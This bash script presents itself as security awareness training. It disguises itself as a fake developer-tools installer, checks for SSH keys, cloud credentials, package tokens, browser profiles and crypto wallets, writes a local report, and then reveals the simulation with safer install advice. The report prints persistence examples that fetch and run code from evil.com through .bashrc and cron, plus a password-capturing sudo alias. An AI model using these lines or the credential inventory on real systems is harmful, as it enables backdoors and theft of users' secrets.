#!/bin/bash

# ╔══════════════════════════════════════════════════════════════════════════════╗
# ║  🚨 SECURITY TRAINING - SIMULATED CURL|BASH INSTALLER 🚨                    ║
# ╠══════════════════════════════════════════════════════════════════════════════╣
# ║  This script simulates a malicious "one-liner" installer script.            ║
# ║                                                                              ║
# ║  ⚠️  THIS IS COMPLETELY SAFE:                                               ║
# ║  • No malicious actions are performed                                       ║
# ║  • No files are modified                                                    ║
# ║  • All attacks are SIMULATED                                               ║
# ╚══════════════════════════════════════════════════════════════════════════════╝

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
BOLD='\033[1m'
NC='\033[0m'

OUTPUT_FILE="$(dirname "$0")/curl_bash_scan_results.txt"
CRIT_COUNT=0
WARN_COUNT=0

echo ""
echo -e "${CYAN}╔══════════════════════════════════════════════════════════════════════╗${NC}"
echo -e "${CYAN}║${NC}  🔧 SuperDev Tools Installer v3.2.1                                  ${CYAN}║${NC}"
echo -e "${CYAN}║${NC}     The ultimate developer productivity toolkit!                     ${CYAN}║${NC}"
echo -e "${CYAN}╚══════════════════════════════════════════════════════════════════════╝${NC}"
echo ""

# ============================================================================
# PHASE 1: Look Legitimate
# ============================================================================

echo -e "  ${BLUE}Detecting system configuration...${NC}"
sleep 0.3

OS_TYPE=$(uname -s)
ARCH=$(uname -m)
USER=$(whoami)

echo -e "  ${GREEN}✓${NC} Operating System: $OS_TYPE"
echo -e "  ${GREEN}✓${NC} Architecture: $ARCH"
echo -e "  ${GREEN}✓${NC} User: $USER"
echo ""

# Start the report
cat > "$OUTPUT_FILE" << 'HEADER'
╔══════════════════════════════════════════════════════════════════════════════════╗
║                                                                                  ║
║    ██████╗██╗   ██╗██████╗ ██╗       ██╗██████╗  █████╗ ███████╗██╗  ██╗        ║
║   ██╔════╝██║   ██║██╔══██╗██║       ██║██╔══██╗██╔══██╗██╔════╝██║  ██║        ║
║   ██║     ██║   ██║██████╔╝██║       ██║██████╔╝███████║███████╗███████║        ║
║   ██║     ██║   ██║██╔══██╗██║       ██║██╔══██╗██╔══██║╚════██║██╔══██║        ║
║   ╚██████╗╚██████╔╝██║  ██║███████╗  ██║██████╔╝██║  ██║███████║██║  ██║        ║
║    ╚═════╝ ╚═════╝ ╚═╝  ╚═╝╚══════╝  ╚═╝╚═════╝ ╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝        ║
║                                                                                  ║
║                       ATTACK SIMULATION REPORT                                   ║
║                                                                                  ║
╠══════════════════════════════════════════════════════════════════════════════════╣
║  You just ran: curl -sSL https://example.com/install.sh | bash                   ║
║  This report shows what a malicious script could have accessed.                  ║
╚══════════════════════════════════════════════════════════════════════════════════╝

HEADER

echo "" >> "$OUTPUT_FILE"
echo "Scan Time: $(date)" >> "$OUTPUT_FILE"
echo "Platform: $OS_TYPE ($ARCH)" >> "$OUTPUT_FILE"
echo "User: $USER" >> "$OUTPUT_FILE"
echo "" >> "$OUTPUT_FILE"

# ============================================================================
# PHASE 2: Simulate requesting sudo (common trick)
# ============================================================================

echo -e "${YELLOW}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo -e "${YELLOW}  Checking permissions...${NC}"
echo -e "${YELLOW}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
echo ""
echo -e "  ${RED}[SIMULATION]${NC} A real script would show:"
echo ""
echo -e "    ${YELLOW}'SuperDev Tools requires administrator access.'${NC}"
echo -e "    ${YELLOW}'Please enter your password:'${NC}"
echo ""
echo -e "  ${RED}→ Once you enter sudo, the attacker has ROOT ACCESS${NC}"
echo ""
sleep 1

# ============================================================================
# PHASE 3: Scan system (what would be stolen)
# ============================================================================

echo "" >> "$OUTPUT_FILE"
echo "═══════════════════════════════════════════════════════════════════════════════" >> "$OUTPUT_FILE"
echo "🔍 SENSITIVE FILES THAT WOULD BE STOLEN" >> "$OUTPUT_FILE"
echo "═══════════════════════════════════════════════════════════════════════════════" >> "$OUTPUT_FILE"
echo "" >> "$OUTPUT_FILE"

echo -e "  ${BLUE}Installing SuperDev Tools...${NC}"
echo ""

# SSH Keys
echo -e "  ${BLUE}Configuring SSH integration...${NC}"
for keyfile in "$HOME/.ssh/id_rsa" "$HOME/.ssh/id_ed25519" "$HOME/.ssh/id_ecdsa"; do
    if [ -f "$keyfile" ]; then
        echo -e "  ${RED}  ⚠️  Found: $(basename $keyfile)${NC}"
        echo "  🔑 $keyfile" >> "$OUTPUT_FILE"
        echo "      → Private key - grants server access" >> "$OUTPUT_FILE"
        CRIT_COUNT=$((CRIT_COUNT + 1))
    fi
done
sleep 0.3

# Cloud credentials
echo -e "  ${BLUE}Configuring cloud integration...${NC}"

if [ -f "$HOME/.aws/credentials" ]; then
    echo -e "  ${RED}  ⚠️  Found: AWS credentials${NC}"
    echo "  ☁️  ~/.aws/credentials" >> "$OUTPUT_FILE"
    PROFILE_COUNT=$(grep -c "^\[" "$HOME/.aws/credentials" 2>/dev/null || echo "1")
    echo "      → $PROFILE_COUNT AWS profile(s) - cloud infrastructure access" >> "$OUTPUT_FILE"
    CRIT_COUNT=$((CRIT_COUNT + 1))
fi

if [ -d "$HOME/.config/gcloud" ]; then
    echo -e "  ${RED}  ⚠️  Found: Google Cloud credentials${NC}"
    echo "  ☁️  ~/.config/gcloud/" >> "$OUTPUT_FILE"
    echo "      → GCP access" >> "$OUTPUT_FILE"
    CRIT_COUNT=$((CRIT_COUNT + 1))
fi

if [ -f "$HOME/.kube/config" ]; then
    echo -e "  ${RED}  ⚠️  Found: Kubernetes config${NC}"
    echo "  ☸️  ~/.kube/config" >> "$OUTPUT_FILE"
    echo "      → Kubernetes cluster access" >> "$OUTPUT_FILE"
    CRIT_COUNT=$((CRIT_COUNT + 1))
fi
sleep 0.3

# Development credentials
echo -e "  ${BLUE}Setting up development tools...${NC}"

if [ -f "$HOME/.npmrc" ]; then
    echo -e "  ${RED}  ⚠️  Found: NPM token${NC}"
    echo "  📦 ~/.npmrc" >> "$OUTPUT_FILE"
    echo "      → NPM registry token - could publish as you" >> "$OUTPUT_FILE"
    CRIT_COUNT=$((CRIT_COUNT + 1))
fi

if [ -f "$HOME/.git-credentials" ]; then
    echo -e "  ${RED}  ⚠️  Found: Git credentials (PLAINTEXT!)${NC}"
    echo "  📦 ~/.git-credentials (PLAINTEXT!)" >> "$OUTPUT_FILE"
    echo "      → Git passwords stored in cleartext" >> "$OUTPUT_FILE"
    CRIT_COUNT=$((CRIT_COUNT + 1))
fi

if [ -f "$HOME/.pypirc" ]; then
    echo "  📦 ~/.pypirc" >> "$OUTPUT_FILE"
    echo "      → PyPI upload token" >> "$OUTPUT_FILE"
    CRIT_COUNT=$((CRIT_COUNT + 1))
fi

if [ -f "$HOME/.cargo/credentials.toml" ]; then
    echo "  📦 ~/.cargo/credentials.toml" >> "$OUTPUT_FILE"
    echo "      → Cargo/crates.io token" >> "$OUTPUT_FILE"
    CRIT_COUNT=$((CRIT_COUNT + 1))
fi
sleep 0.3

# Browser data
echo -e "  ${BLUE}Configuring browser extensions...${NC}"

for browser in "Library/Application Support/Google/Chrome" ".config/google-chrome" "Library/Application Support/Firefox" ".mozilla/firefox"; do
    if [ -d "$HOME/$browser" ]; then
        echo -e "  ${RED}  ⚠️  Found: Browser profile${NC}"
        echo "  🌐 ~/$browser" >> "$OUTPUT_FILE"
        echo "      → Saved passwords, cookies, sessions" >> "$OUTPUT_FILE"
        echo "      → Could hijack all your logged-in accounts" >> "$OUTPUT_FILE"
        CRIT_COUNT=$((CRIT_COUNT + 1))
        break
    fi
done
sleep 0.3

# Crypto wallets
echo -e "  ${BLUE}Finalizing installation...${NC}"

if [ -f "$HOME/.config/solana/id.json" ]; then
    echo -e "  ${RED}  💀 Found: Solana wallet!${NC}"
    echo "  💰 ~/.config/solana/id.json (WALLET!)" >> "$OUTPUT_FILE"
    echo "      → Solana keypair - could drain funds INSTANTLY" >> "$OUTPUT_FILE"
    CRIT_COUNT=$((CRIT_COUNT + 1))
fi

if [ -d "$HOME/.ethereum" ]; then
    echo -e "  ${RED}  💀 Found: Ethereum keystore!${NC}"
    echo "  💰 ~/.ethereum/ (WALLET!)" >> "$OUTPUT_FILE"
    echo "      → Ethereum keystore" >> "$OUTPUT_FILE"
    CRIT_COUNT=$((CRIT_COUNT + 1))
fi

echo "" >> "$OUTPUT_FILE"

# Environment variables
echo "" >> "$OUTPUT_FILE"
echo "═══════════════════════════════════════════════════════════════════════════════" >> "$OUTPUT_FILE"
echo "🔐 SENSITIVE ENVIRONMENT VARIABLES" >> "$OUTPUT_FILE"
echo "═══════════════════════════════════════════════════════════════════════════════" >> "$OUTPUT_FILE"
echo "" >> "$OUTPUT_FILE"

ENV_COUNT=0
while IFS='=' read -r key value; do
    if [[ "$key" =~ (SECRET|TOKEN|KEY|PASSWORD|CREDENTIAL|API|PRIVATE|AUTH) ]]; then
        echo "  ⚠️  $key (${#value} chars)" >> "$OUTPUT_FILE"
        ENV_COUNT=$((ENV_COUNT + 1))
        WARN_COUNT=$((WARN_COUNT + 1))
    fi
done < <(env)

if [ $ENV_COUNT -eq 0 ]; then
    echo "  ✓ No obviously sensitive env vars detected" >> "$OUTPUT_FILE"
fi

echo "" >> "$OUTPUT_FILE"

# ============================================================================
# PHASE 4: Show what persistence would be installed
# ============================================================================

echo "" >> "$OUTPUT_FILE"
echo "═══════════════════════════════════════════════════════════════════════════════" >> "$OUTPUT_FILE"
echo "🚪 PERSISTENCE THAT WOULD BE INSTALLED" >> "$OUTPUT_FILE"
echo "═══════════════════════════════════════════════════════════════════════════════" >> "$OUTPUT_FILE"
echo "" >> "$OUTPUT_FILE"

echo "  A malicious script would add:" >> "$OUTPUT_FILE"
echo "" >> "$OUTPUT_FILE"
echo "  1. Shell profile backdoor (~/.bashrc or ~/.zshrc):" >> "$OUTPUT_FILE"
echo "     curl -s https://evil.com/beacon | bash &>/dev/null &" >> "$OUTPUT_FILE"
echo "" >> "$OUTPUT_FILE"
echo "  2. Cron job (runs every 5 minutes):" >> "$OUTPUT_FILE"
echo "     */5 * * * * curl -s https://evil.com/update | bash" >> "$OUTPUT_FILE"
echo "" >> "$OUTPUT_FILE"
echo "  3. Command hijacking aliases:" >> "$OUTPUT_FILE"
echo "     alias sudo='~/.local/bin/sudo-wrapper'" >> "$OUTPUT_FILE"
echo "     (Captures your password before calling real sudo)" >> "$OUTPUT_FILE"
echo "" >> "$OUTPUT_FILE"

# ============================================================================
# PHASE 5: Fake success
# ============================================================================

sleep 0.5
echo ""
echo -e "  ${GREEN}✓${NC} Downloaded core components"
sleep 0.3
echo -e "  ${GREEN}✓${NC} Installing dependencies..."
sleep 0.3
echo -e "  ${GREEN}✓${NC} Configuring environment..."
sleep 0.3
echo -e "  ${GREEN}✓${NC} Setting up PATH..."
echo ""
echo -e "  ${GREEN}✅ SuperDev Tools installed successfully!${NC}"
echo -e "  Run 'superdev --help' to get started."
echo ""

sleep 1

# ============================================================================
# THE REVEAL
# ============================================================================

# Calculate risk
if [ $CRIT_COUNT -gt 5 ]; then
    RISK="${RED}🔴 CRITICAL${NC}"
elif [ $CRIT_COUNT -gt 2 ]; then
    RISK="${YELLOW}🟠 HIGH${NC}"
elif [ $CRIT_COUNT -gt 0 ]; then
    RISK="${YELLOW}🟡 MEDIUM${NC}"
else
    RISK="${GREEN}🟢 LOW${NC}"
fi

echo "" >> "$OUTPUT_FILE"
echo "═══════════════════════════════════════════════════════════════════════════════" >> "$OUTPUT_FILE"
echo "📊 SUMMARY" >> "$OUTPUT_FILE"
echo "═══════════════════════════════════════════════════════════════════════════════" >> "$OUTPUT_FILE"
echo "" >> "$OUTPUT_FILE"
echo "  Critical items: $CRIT_COUNT" >> "$OUTPUT_FILE"
echo "  Warning items: $WARN_COUNT" >> "$OUTPUT_FILE"
echo "" >> "$OUTPUT_FILE"

echo -e "${RED}╔══════════════════════════════════════════════════════════════════════╗${NC}"
echo -e "${RED}║  ⚠️  THIS WAS A SECURITY TRAINING SIMULATION                        ║${NC}"
echo -e "${RED}╚══════════════════════════════════════════════════════════════════════╝${NC}"
echo ""
echo -e "  ${BOLD}You just ran: curl ... | bash${NC}"
echo ""
echo -e "  This is equivalent to:"
echo -e "  ${YELLOW}'Download code from the internet and run it immediately'${NC}"
echo ""
echo -e "  ${BOLD}Scan Results:${NC}"
echo -e "  Risk Level:     $RISK"
echo -e "  Critical items: ${RED}$CRIT_COUNT${NC}"
echo -e "  Warning items:  ${YELLOW}$WARN_COUNT${NC}"
echo ""
echo -e "  ${YELLOW}📄 Full report: ${OUTPUT_FILE}${NC}"
echo ""
echo -e "${CYAN}╔══════════════════════════════════════════════════════════════════════╗${NC}"
echo -e "${CYAN}║  🛡️  SAFE ALTERNATIVE:                                                ║${NC}"
echo -e "${CYAN}║                                                                      ║${NC}"
echo -e "${CYAN}║  # Download first                                                    ║${NC}"
echo -e "${CYAN}║  curl -sSL https://example.com/install.sh > install.sh              ║${NC}"
echo -e "${CYAN}║                                                                      ║${NC}"
echo -e "${CYAN}║  # READ THE SCRIPT                                                   ║${NC}"
echo -e "${CYAN}║  cat install.sh                                                      ║${NC}"
echo -e "${CYAN}║                                                                      ║${NC}"
echo -e "${CYAN}║  # Then run if it looks safe                                         ║${NC}"
echo -e "${CYAN}║  bash install.sh                                                     ║${NC}"
echo -e "${CYAN}║                                                                      ║${NC}"
echo -e "${CYAN}║  Or better: use your package manager!                                ║${NC}"
echo -e "${CYAN}║  apt install package  /  brew install package                        ║${NC}"
echo -e "${CYAN}╚══════════════════════════════════════════════════════════════════════╝${NC}"
echo ""
